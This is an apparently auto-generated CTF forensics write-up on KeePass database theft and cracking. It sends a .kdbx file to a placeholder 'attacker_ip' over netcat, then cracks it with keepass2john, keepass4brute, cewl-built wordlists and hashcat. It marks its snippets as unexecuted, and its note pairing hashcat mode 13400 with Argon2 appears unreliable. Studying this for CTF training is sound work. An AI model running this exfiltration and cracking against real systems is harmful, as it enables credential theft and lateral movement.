# CTF Forensics - Linux and Application Forensics - KeePass Database Extraction and Cracking (H7CTF 2025)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3A05D2A24C35E7D`
> Repository: ljagiello/ctf-skills
> Original path: ctf-forensics/linux-forensics.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-forensics/linux-forensics.md#keepass-database-extraction-and-cracking-h7ctf-2025
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Moby Dock): KeePass database (.kdbx) found on compromised system contains SSH keys or credentials for lateral movement.

## Concept

Apply the documented KeePass Database Extraction and Cracking (H7CTF 2025) technique when a challenge shows the same pattern.

## Objective

Apply the documented KeePass Database Extraction and Cracking (H7CTF 2025) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 3/3 snippets parsed; none executed.

## Indicators

- (Moby Dock): KeePass database (.kdbx) found on compromised system contains SSH keys or credentials for lateral movement.
- KeePass Database Extraction and Cracking (H7CTF 2025)

## Tools

netcat, python, hashcat, git

## Phases

### analysis: Recognize KeePass Database Extraction and Cracking (H7CTF 2025)

(Moby Dock): KeePass database (.kdbx) found on compromised system contains SSH keys or credentials for lateral movement.

### exploitation: KeePass Database Extraction and Cracking (H7CTF 2025)

Apply the documented keepass database extraction and cracking (h7ctf 2025) technique with challenge-specific parameters and inspect the result.

```bash
# On target: base64 encode and send via netcat
base64 .system.kdbx | nc attacker_ip 4444

# On attacker: receive and decode
nc -lvnp 4444 > kdbx.b64 && base64 -d kdbx.b64 > system.kdbx
```

### analysis: KeePass Database Extraction and Cracking (H7CTF 2025) (implementation 2)

Apply the documented keepass database extraction and cracking (h7ctf 2025) technique with challenge-specific parameters and inspect the result.

```bash
# Standard keepass2john (KeePass v3 only)
keepass2john system.kdbx > hash.txt

# For KeePass v4 (KDBX 4.x with Argon2): use custom fork (no Makefile; Python and Perl scripts only)
git clone https://github.com/ivanmrsulja/keepass2john.git
python3 keepass2john/keepass2john.py system.kdbx > hash.txt
# Perl alternative: perl keepass2john/keepass2john.pl system.kdbx > hash.txt

# Alternative: keepass4brute (direct brute-force)
python3 keepass4brute.py -d wordlist.txt system.kdbx
```

### analysis: KeePass Database Extraction and Cracking (H7CTF 2025) (implementation 3)

Apply the documented keepass database extraction and cracking (h7ctf 2025) technique with challenge-specific parameters and inspect the result.

```bash
# Generate wordlist from related website content
cewl http://target:8080 -d 2 -m 5 -w cewl_words.txt

# Add theme-related keywords manually
echo -e "expectopatronum\nharrypotter\nalohomora" >> cewl_words.txt

# Crack with hashcat (Argon2 = mode 13400)
hashcat -m 13400 hash.txt cewl_words.txt
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-forensics/linux-forensics.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-forensics/linux-forensics.md#keepass-database-extraction-and-cracking-h7ctf-2025

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
